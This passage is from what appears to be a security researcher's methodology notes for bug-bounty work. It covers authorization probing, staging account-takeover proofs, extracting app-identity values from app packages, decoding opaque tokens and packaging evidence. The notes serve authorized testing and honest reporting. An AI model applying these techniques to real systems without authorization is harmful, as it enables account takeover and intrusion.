decoder raised here; the verdicts are on a different path and are
unaffected; the control was re-run separately and its log is attached"* -
costs nothing and protects every other claim in the document from being
discounted. A triager who finds an unexplained `decode failed` in an
evidence file and no note about it will reasonably assume the whole run is
sloppy.

A useful corollary: **an assertion that never fires is not a pass.** Write
the probe so that the success path *prints the value* and the failure path
*prints a different, unmistakable marker*. If both print nothing, you have
no result.

### L-TENANTBOUNDARY - a third-party broker's verdict is per-tenant, not per-vendor

When a backend hands work to a third-party broker - an identity provider,
an attesting relying party, a payment or risk vendor - that broker usually
serves **many tenants** from one deployment, and **each tenant has its own
policy**. A rejection you observed on tenant A says nothing about tenant B.

So a proof built on the broker's behaviour does not transfer across
environments when the broker's tenant changes. Check, before assuming a
staging proof covers production:

* the broker's host **and path prefix** - a `/dev/` prefix against a
  `/prod/` prefix is a different tenant;
* whether the request carries a tenant, realm, issuer or policy id that
  differs between the two;
* whether the app-identity or credential policy is per-tenant configuration
  (very often it is).

When it differs, **re-run the whole escalation on the other tenant**. Do not
carry the verdict across. Re-running is cheap; a wrong carry-over is a
report that says "verified in production" and is not.

### L-NOVAR - a mutation you cannot type-validate cannot be adjudicated for authorization

A GraphQL endpoint that answers every unauthorized mutation with a
**generic** error has told you about the *body*, not about the *credential*.
The request was rejected at validation, so the authorization decision was
never reached - the mutation is **unadjudicated**, not safe.

Split the mutation set by whether a **type-valid request can be built for
it at all**:

* a mutation whose arguments are **all optional or absent** can be sent
  with `{}` and no variables; that request is type-valid, so the server
  *must* reach an authorization decision. **Replay exactly those** - they
  are the entire adjudicable subset, and they are usually a small,
  hand-checkable handful.
* a mutation with a **required argument** cannot be asked the question
  without inventing a value, and the invented value is what creates or
  mutates state. **Leave those alone** and record them as *not adjudicated*.

Never let "the generic error came back for the other 147" be reported as
"the other 147 are protected". Say: *147 were not adjudicated, for a stated
reason*. That is a defensible sentence; the other one is not.

The same shape applies to any API with a typed body: if you cannot produce
a well-formed request, you cannot test the authorization on it.

### L-REFRESH - the wordlist is stale before the target is

An asset inventory built from a wordlist is only as current as the
wordlist. Before you treat "I probed every host" as coverage, **re-run the
enumeration** and diff it against what you have already tested.

On a mature programme the refresh is where new surface actually appears:
hosts that were never alive before, deployments that were stood up since
your last pass, and — commonly — a **new gateway product** fronting an
existing backend, which you would otherwise never think to probe because
you have never seen it before.

Two things make the refresh worth the time:

* keep the **never-probed** set as a first-class list and sweep it
  deliberately - "resolved but never probed" is the single most useful
  column in an inventory;
* a newly-discovered host is often the **shape** of a whole family (a
  `twilio.`, a `partner-onboarding.`, a `static-…`), so when one new name
  is live, look for its siblings.

### L-STATUSORIGIN - an edge status code is a routing answer, not an auth verdict

Intermediaries answer before the origin does, and their status codes are
about **routing and shape**, not about the credential:

* `404` - no route / no object.
* `401` - route exists, credential wanted.
* `403` - route exists, one policy passed and a **second** rejected.
* `405` - route exists, method wrong.
* `400` **with a body** - route exists and is complaining about the
  request; a `400` with an empty body on a host where everything else is
  `404` is a route that wants a different shape, not a dead route.
* `409` - the route exists and the resource is not in a servable state.
* `421 Misdirected Request` - the request was routed to a server that will
  not serve that host: a **Host-header or distribution split**, and a
  clean proof that the two deployments are separate distributions rather
  than one vhost.
* `200` **with an empty token** - the route exists and issued nothing;
  it is not a successful authentication.
* a **TCP connection that opens and then never completes the TLS
  handshake** - a **network filter**, not a request-level rule. There is no
  request to shape, so "bypassing the WAF" is the wrong frame entirely.

Read the body, not the code, before you decide what a status means. And
when a control distinguishes *filter* from *branch* - a value the filter
rejects but the server ignores, landing on a default chooser - **read the
returned menu**. A menu is not the branch.

---

## General lessons (2026-11-07, fifth block - app identity, pre-existing accounts, per-journey policies, auth levels)

### L-APPIDENTITY - an identity derived from a publicly distributable artefact is not a control

Mobile and desktop authenticators increasingly check that a request came from
*the app* rather than from a script. The check is usually an **app id** or
**facet id** derived from the application's own **signing certificate**
(e.g. a fixed prefix plus a hash of the DER certificate), sometimes with a
platform-specific prefix.

That value is **not a secret**. It is a pure function of an artefact the
attacker can simply download and install, and it identifies *which app*
produced a request - it cannot authenticate *who* produced it. A relying
party that treats it as an authentication factor has a check that every
user of the app passes for free.

**Two consequences for the hunt.**

1. When a chain stops at an app-identity rejection, **the artefact is
   usually already in your workspace** - an APK, an IPA, an installer, a
   CI build, a container image. Read the client SDK's derivation code first
   to prove exactly what the value is, then extract it. Do not assume it is
   unobtainable because a previous session could not obtain it.
2. When the value *is* unobtainable, it is usually only a **product
   identifier**, and the report should say so rather than claiming the chain
   is blocked.

**And the same logic applies to any "only the vendor app can do this"
claim**: if the check's inputs are all shipped to every user, it is a
product identifier. Ask what an attacker can compute from the artefact they
already downloaded.

### L-PREEXISTING - prove the takeover against an account that already existed

The strongest objection to any account-takeover proof is *"you took over an
account you had just created yourself"*. It is strong enough to close the
report on its own.

**Split the run across two processes.** The first creates one test account
and exits, writing only the account's id to a file. The second - holding no
cookie, no session, no token and no credential, and **creating nothing** -
reads that id and performs the takeover. If the takeover completes in the
second process, the account pre-existed the attack, and the objection has no
ground.

It costs one extra script invocation and it converts an argument into a
measurement. It also gives you the natural place to record the **boundary**
(the second attempt against the same account), because the boundary is a
property of the account's state and the state is now known to have been
consumed by the attack.

### L-AAIDPOLICY - the accepted authenticator set is per journey, and it is in the challenge

Attestation-based flows usually publish, in the challenge itself, the set of
**authenticator ids** the server will accept - often inside a `policy`
structure with `accepted` / `disallowed` lists, and often **different for
every journey** in the same tree. A device-registration journey and a
passcode-registration journey under the same authentication contract can
accept entirely disjoint sets.

**Read the accepted set out of the challenge and use one of those values.**
Hardcoding the constant you met in the first journey is the single most
common reason a later journey "fails on the payload": the payload is fine
and the identifier in it belongs to a different journey.

When a journey refuses a payload, **diff its challenge against the one that
works**, key by key: the policy, the header extension list, the operation
code, the version. The difference names the work that is actually missing -
in one observed case, the failing journey carried a different set of
authenticator ids **and** twice as many header extensions, which is what
identified it as a different kind of registration rather than a malformed one.

### L-AUTHLEVEL - an auth-level refusal is not an authorization verdict

When an API gateway sits in front of the origin, it enforces an
**authentication level** policy before the origin sees the request. A session
that authenticated successfully but at too low a level is refused with an
authorisation-shaped error (`INVALID_AUTH_TOKEN`, `insufficient_scope`,
`step-up required`, and so on), frequently with a `source` naming the
gateway.

**That refusal is a statement about the level, not about the object.** It
fires before any customer check, so it is **not** evidence that a
cross-tenant read failed - and equally, it is **not** evidence that the
object is protected. Two consequences:

* When testing an id-taking operation with a low-privilege session, a
  level refusal tells you nothing about authorization. You must raise the
  session's level first, or the operation is **unadjudicated**.
* When reporting a takeover, **measure and state what the stolen session
  does not reach.** "Profile data yes, financial operations no - the
  gateway refused on auth level before any customer check" is a sentence
  that makes the rest of the report trustworthy. A report that claims full
  account control without measuring the refusal is the one that gets
  closed.

### L-BOUNDARYMEASURE - measure what the credential does NOT reach

When you demonstrate access, the boundaries are part of the finding, not a
disclaimer bolted on afterwards. Measure them, in the same run:

* **which operations answer and which refuse** (and *why* they refuse);
* **what state the attack consumed** - re-run the victim's own identical
  request and show it is now refused;
* **whether the attack reaches an already-established account** or only
  fresh ones;
* **whether a neighbouring route works around the boundary** - and if it
  does not, say that too, with the measurement.

A negative measurement is worth as much as a positive one, and it is what
stops a reviewer from thinking you did not look. Two of the strongest
results in one session were negative: a second attempt against the same
account was refused (so the attack is bounded), and a neighbouring
migration route issued a token bound to the *caller* rather than to the
named principal (so that route is the same defect, not a second one).

### L-FALSEPREMISE - the blocker in your report can be a false premise

A report that says *"the chain stops because value X cannot be obtained"*
records a **statement about one session**, not a law. The next session may
find X sitting in a directory, in a build artefact, in a container layer, in
a package cache, or in a file the reporter downloaded weeks ago.

Before you write that sentence:

* search the workspace for the artefact the value is derived from - by name,
  by extension, by package id, by version string;
* check whether the *value* appears in any prior log, note or transcript;
* and if the value really is unobtainable, say **what it is** and **why it
  cannot authenticate anyone**, because "we could not compute it" is a
  statement about your tooling, not about the target.

When a report has shipped a claim like this and the premise turns out to be
wrong, **correct it in every artefact that carries it** - the report, the
findings register, the notes, the checklist - and mark the superseded
statement in place, with the revision that replaced it. Editing the report
silently leaves the next session reading a stale claim and re-deriving the
wrong conclusion.

---

## General lessons (2026-11-08, sixth block - packaging, citation resolution, secret redaction, identifier provenance)

### L-PACKAGESELFVERIFY - the archive must be able to prove it is complete

When you hand a programme an archive instead of a pile of attachments, the
archive *becomes* the artefact. Build it with a script that **resolves the
citations out of your own documents** - never from a hand-written file list,
which rots - copies in what those citations point at, and then **verifies the
archive it just wrote**:

1. every member is **non-empty**;
2. every citation resolves **inside the archive**, not merely on your disk -
   a reviewer who receives only the archive must be able to follow every path;
3. every identifier in the archive is one you can **prove** you created (see
   L-IDPROV);
4. no **live secret** is in any shipped file (see L-REDACTPRECISE).

The build must **fail** when it cannot prove those four things. An archive
that ships with "I think everything is in there" is worse than no archive:
it looks complete and is not. Re-run the build after **every** edit to the
documents - a copy that was correct when you wrote it is not correct after
the next paragraph.

Generate the archive's **index** from the same pass, so the index cannot
describe a different package than the one you built, and state plainly what
is deliberately **not** in it and why.

### L-CITATIONPROSE - a prose mention of a path is not a claim pointing at a file

Any scanner that reads path-shaped tokens out of your documents will
eventually read a **prose mention** as a citation: a sentence that says "the
scripts live under `evidence/`", a table that names a directory, or a note
that mentions a file **that does not exist**. Both failure modes are silent
unless you look for them:

* a **directory** token resolves to the whole tree, and the archive quietly
  grows by hundreds of files that **no claim points at** - which defeats the
  entire purpose of assembling a package out of claims;
* a **file** token that does not exist is either a **dangling citation** (the
  build fails, correctly) or, worse, it gets **silently dropped** and the
  reader is left with a claim pointing at nothing.

The rule: **expand a directory token only when it names a deliberate set**
(the directories you ship wholesale); treat any other directory token as
prose. And **never weaken a citation check to make a build pass** - a
genuinely broken citation must break the build. Fix the prose instead: write
the path so it does not read as a citation.

### L-REDACTPRECISE - redact secrets at package time, with a pattern precise enough to spare your own tooling

Your own working scripts often contain a live secret - a webhook, a token, an
API key - and the channel you used during the session is part of the
engagement record. Ship the script, not the secret.

* **Redact on the way into the archive**, and **leave the on-disk originals
  intact**. The originals still work; the shipped copies are what a third
  party sees.
* **Use a precise pattern** - the URL **plus** the token, not "does this blob
  contain the word `discord`". A naive substring test also matches **your own
  redactor's pattern source**, and you will ship a broken tool or, worse,
  ship the secret because your check silently stopped matching.
* **Strip the secret before any other scan runs.** A webhook **id** is often
  a long digit run and will be read as a customer id, a session id, or
  anything else that is digit-shaped. Clean the text first, then scan it.
* **Say what the channel was**, in the archive's own index: whose it was, what
  it was used for, and that nothing was sent to the target, to an employee,
  or anywhere public. A reader who finds a webhook in an evidence bundle needs
  that context immediately, not in a reply six emails later.

### L-IDPROV - prove that every identifier in your evidence is yours

Programmes that forbid touching real accounts expect you to **prove** that
every customer, order, invoice and account id in your evidence is one you
created. An assertion ("all ids are synthetic") is worth far less than a
proof, and a proof is mechanical:

* identify the **single mutation or endpoint** through which an id can enter
  your engagement - for a CIAM, the account-creation mutation - and say so
  explicitly;
* place every id on **several independent kinds of evidence**, so no single
  log carries the whole claim: the **response** that minted it; the
  **script** whose source creates it and whose output contains it; the
  **run** that printed it; a **registry** with a per-id provenance note; and
  the **deliberate non-existent controls** that prove a refusal is a missing
  subject rather than a missing permission;
* **fail the build** if any id cannot be placed.

**The per-run log is not the primary record - the session transcript is.** A
flat log filename is overwritten by the next run of the same script, so a
note that quotes it may quote the wrong run. That is not a rare accident: it
happened to four ids in one engagement, and the class of evidence that covers
it - "the run that printed this, as the transcript still holds it" - is what
closed the proof.

### L-NONEMPTY - "the file exists" is not "the file has content"

A file can be truncated to zero bytes and still pass every existence check.
Logs get truncated when a run is killed, when a pipeline is interrupted, and
when a redirect is opened before the producer writes. In an evidence bundle a
zero-byte file is worse than a missing one: it looks like evidence and is
empty.

* **Assert non-empty on every member** of the archive, not merely present;
* **restore from the authoritative dated copy** when a log is empty, and keep
  per-run directories so an authoritative copy exists;
* keep a repair script that re-fills the known-empty files from their dated
  originals, and run it as part of the build.

---

## General lessons (2026-11-08, seventh block - generated numbers, provenance of rewritten values, document layout)

### L-GENERATEDNUM - a tool that rewrites numbers must know which numbers are its own

Numbers that appear in more than one artefact (a member count, a citation
count, an archive size, a line count, a token total) go stale the moment any
of those artefacts is edited. The reflex is to make them **generated**: a
script reads the built artefact and rewrites every occurrence in every
document.

**Do not implement that with a generic pattern.** The obvious version -
"replace every `NNN members` and every `X.XX MB`" - is wrong, because your
corpus contains **numbers of its own**: a directory that was 5.61 MB, a
decompile pruned of 30.35 MB, a backup zip of 2.78 MB, a sentence recording
that a build once grew to 933 members. A generic pattern cannot tell a
*generated* number from a *historical fact* that happens to have the same
shape, so it rewrites both. In one engagement this silently corrupted the
historical record of five documents, and the corruption was invisible: the
numbers still looked plausible.

The rules that make generated numbers safe:

* **Anchor the rewrite on the values you last wrote**, kept in a small state
  file. The script can then only ever undo or redo **its own** writes. A
  number it has never written is a number it must not touch.
* **Anchor numeric matches on a digit boundary.** `3.07 MB` must not be found
  inside `13.07 MB`.
* **Escape every pattern before it reaches the regex engine.** `**452**
  members` is literal text; unescaped, `**` is a repeat operator and the
  pattern either fails to compile or means something else entirely.
* **Format the replacement, and check what you actually wrote.** An
  unformatted template string (a percent-s placeholder) written into a
  document is a bug that looks like content. Read the file back after the
  write.
* **Assert that the historical facts survive.** Keep a list of the corpus's
  historical values and **fail the run** if a rewrite would remove one. A
  guard that is never exercised is not a guard - write a test that runs the
  *old* generic behaviour and asserts it *does* break a sentinel, then runs
  the anchored behaviour and asserts it does not.

**When a generated rewrite has already gone wrong, recover from the artefact
you built before the damage.** If the archive, the report or the log was
produced before the tool misfired, it still holds the correct text - take the
damaged documents back out of it **verbatim** rather than reconstructing them
by hand, and keep the damaged copies as a backup. A hand-reconstructed
historical number is a guess wearing the costume of a fact.

**The general lesson is not about regexes: a generated number needs a recorded
provenance.** The same discipline that proves every customer id in your
evidence is yours applies to every number a tool writes into your documents.
If a reader cannot tell which numbers you generated and which you observed,
the generated ones are not evidence of anything.

### L-PACKAGELAYOUT - put every document in one place, and keep the working set out of it

When a programme receives an archive plus a set of documents, the documents
must be findable. Scatter them across the project root and the reviewer
finds three of five. Consolidate every document - the reports, the cover
sheet, the register, the checklist, the scope note, the generated index -
into **one folder**, and say in the cover sheet exactly where each one lives.

Three things follow from the move, and all three are worth doing on purpose:

* **Paths are what every check is built on.** Update the scripts that
  construct paths, and sweep every absolute path in every document and
  assert each one exists. A checker that resolves paths it no longer
  verifies is worse than no checker.
* **A move finds real defects in your own tooling.** A consistency checker
  that identified reports by a *heuristic* ("does it contain the word
  Summary?") started failing the moment a non-report moved into the same
  folder. Replace heuristics with **explicit lists**, and narrow checks
  deliberately - and say in the notes what you narrowed, so a reviewer can
  confirm the check did not get weaker.
* **Keep the archive itself out of the documents folder**, at the top of the
  project, so the one file to hand over cannot be mistaken for part of the
  working set.

---

## General lessons (2026-11-08, eighth block - the render, and the whole-line anchor)

### L-RENDER - a broken table does not fail a structural scan, it fails to BE a table

Every check you write about a document reads the **source**: the claim is
present, the cited path exists, the row has the right words, the number is the
number your script wrote. All of those can be true of a document that renders
as a wall of pipes.

**A markdown table is not a table because it contains pipes.** It is a table
because it has a header row, a separator row, and contiguous data rows under
them. Break any one of those and the renderer ends the table there and prints
everything after it as literal text. The words are still in the file. The
reviewer reads a paragraph of `| 42 | the thing | that happened |`.

Three defect classes, all silent in the source:

* **A blank line inside the table.** It ends the table. A blank line *between*
  two tables is correct and must survive - the difference is that the row below
  a blank line starts its own header, or does not.
* **A row with the wrong number of cells.** The renderer drops the extra ones.
  A row with too few loses its tail silently.
* **A row split across two physical lines.** The tail stops being cells and is
  printed as a stray paragraph.

So the rule is: **render what the reader gets, not just what the source
contains.** A scan of the source proves the text is present. It proves nothing
about whether the text is a table. Those are different questions and only one
of them is what a triager experiences. Six defects of this class survived four
independent audits of a delivered report set - every audit was green, and the
register a reviewer opens first was rendering as prose.

**The mechanical gate.** Parse the document with a real markdown renderer and
assert:

1. no block of rows renders as a paragraph (a headerless row block);
2. every row's cell count equals its header's (escape-aware: `\|` is not a
   separator, and an unescaped `|` inside a code span in a cell is itself a
   defect);
3. no non-row line sits between two rows (a split row).

Then **self-test the gate**: one instance of each defect class, plus clean
documents that must produce nothing. A gate that cannot fail is worse than no
gate, because it manufactures confidence.

### L-ANCHOR - a generator that edits a document must anchor on whole lines

The bug class that produces broken tables in the first place is the **prefix
anchor**:

```python
t.replace(anchor, anchor + block, 1)      # anchor is a PREFIX of a longer line
```

The insert lands in the **middle** of that line, and the tail of the line is
orphaned onto its own physical line. For a table row the tail stops being
cells. The text is still in the file, so every "the document contains the
claim" check keeps passing and the damage ships.

Three rules, and they are cheap:

* **Anchor on a complete, unique line.** A helper that *refuses* an anchor
  which is only a prefix of a longer line turns a careful habit into a
  guarantee.
* **A prefix may LOCATE a line; the insert happens at the line boundary.**
  Sometimes the only stable handle on a line is a prefix, because the line's
  own text is regenerated on every run. That is fine - locate by prefix, then
  insert at the boundary.
* **Never append table rows without a header.** Rows with no header above
  them render as literal text, and no source-level check notices.

And a rule about the generator itself: **make it one-shot.** A script that
appends rows will, if it is ever run twice, append them twice - and the second
copy is a perfectly well-formed table, so no scanner will complain. Put a
guard at the top that refuses to re-run, and keep the guard honest: the
duplicate is invisible to everything except the row-number audit.

Both lessons have the same shape: **the thing you are checking is not the
thing that is delivered.** The source is not the render. The generator's
intent is not the generator's output. Check the delivered artefact, and make
the check mechanical.

## General lessons (2026-11-13 - comment/feedback surfaces: excess fields, opaque tokens, and the impact gate)

### L-EXCESS-FIELD - a field nobody reads is exposure, not a finding

An unauthenticated JSON list routinely carries more than the UI consumes: an
internal numeric `user_id` of the *commenter*, an `email_avatar_url`, a
`team_id`, a `share_password` key. None of that is a vulnerability on its own.
Three gates decide it, and **all three must pass** before it is reportable:

1. **Is it absent from the surface the program already publishes?** If the
   same value is rendered on the public page (e.g. the SSR payload embeds the
   same object), the program has already published it - kill the finding on
   that ground alone. Check the *rendered* page and the JSON, not the API alone.
2. **Does the value unlock anything?** Take the leaked identifier and feed it
   back in as an input on every read route (`?user_id=`, `?author_id=`,
   `/api/user/{id}/...`, `/api/media?owner_id=`). If every route either 401s,
   404s, or returns *your own* record (the parameter is ignored), the id is
   inert - it is a label, not a key. Inert identifiers are Info at most.
3. **Is the derivation provable?** A field named `email_avatar_url` invites the
   claim "that is a hash of the e-mail, so it is an e-mail oracle". If you
   cannot produce the derivation, the claim is a theory and the finding is
   `needs-verification`, not `live-positive`. Do not let a suggestive field
   name carry the weight of a proof.

Gate 2 is the one hunters skip, and it is the one that decides severity. An
identifier that unlocks nothing has no impact, no matter how sensitive its
name looks.

### L-CROCKFORD - 8-char tokens that exclude I, L, O, U are Crockford Base32

An opaque id or filename of 8 lowercase alphanumerics whose alphabet is
`0123456789abcdefghjkmnpqrstvwxyz` (note the absent `i`, `l`, `o`, `u`) is
**Crockford Base32**: 8 chars x 5 bits = 40 bits = exactly 5 bytes. Decode it
and you can compare raw bytes instead of guessing string encodings.

Two practical consequences:

* **A truncated digest shows up as a byte-window.** Decode the token to 5
  bytes, then search for those bytes inside every digest (md5/sha1/sha256/
  sha3/blake2) of every plausible input, **at every offset**. A truncated hash
  keeps its surviving bytes contiguous, so a window hit identifies the whole
  construction even if you never guessed the right prefix.
* **A 20-bit field is too short to brute-force.** If you split the token and
  try to crack only half of it, expect **false positives**: roughly
  `trials / 2^20` random hits (a 100k-trial search over 19 separate targets
  gives ~1.3 expected random hits). When an offline cracker prints a "match"
  for a candidate that is obviously nonsense (a random base64 blob scraped
  from your own notes, a token-shaped string), that is the expected random hit
  of the search, not a break. **Always sanity-check the candidate address
  before believing the match.**

### L-CHECK-ORDER - probe a write route's authorisation with a MALFORMED body

You often need to know whether a write route enforces a privacy gate, but the
programme forbids writing to a third party. You do not have to choose between
knowing and violating: **send a body that fails validation**, so nothing can be
inserted, and read the status code to learn the ORDER of the checks.

* `403` (resource-level refusal) -> the gate runs **before** validation, so a
  well-formed body would also be refused. The write is unreachable on that
  resource. **Conclusion is safe.**
* `422` (field-level validation) -> validation runs first; a well-formed body
  would have reached the insert. The write is reachable. **Conclusion: the
  gate was NOT tested - say so.**

This is the only way to test a write route's authorisation without writing, and
it is honest: the 422 case tells you the gate was never evaluated.

### L-NEGATIVE - "not found" vs "unauthorized" is only an oracle if the list is private

When a route answers `404` for a foreign id and `403` for an id you own, that
distinction looks like an existence oracle. Check the parent: if the parent's
listing is already publicly readable, the oracle discloses nothing you did not
already have. Record the three-way decision (`401` / `404` / `403`) as
**correct enforcement** and note that the oracle is inert, rather than
inflating it into a finding.

Always close the loop with an **integrity re-read**: capture the full resource
list before, re-read it after every phase, and diff. If you never sent a
successful mutation, the diff must be empty - and printing "ALL INTACT: True"
is what turns a negative into a defensible result.
